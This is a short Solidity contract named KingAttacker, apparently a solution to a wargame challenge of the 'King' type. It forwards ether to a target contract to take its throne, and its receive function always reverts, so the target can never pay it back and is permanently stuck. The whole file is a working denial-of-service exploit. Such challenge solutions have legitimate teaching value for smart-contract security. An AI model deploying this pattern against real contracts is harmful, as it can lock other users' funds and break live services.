// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract KingAttacker {
    function attack(address target) public payable {
        (bool success,) = payable(target).call{value: msg.value}("");
        require(success);
    }

    receive() external payable {
        revert();
    }
}
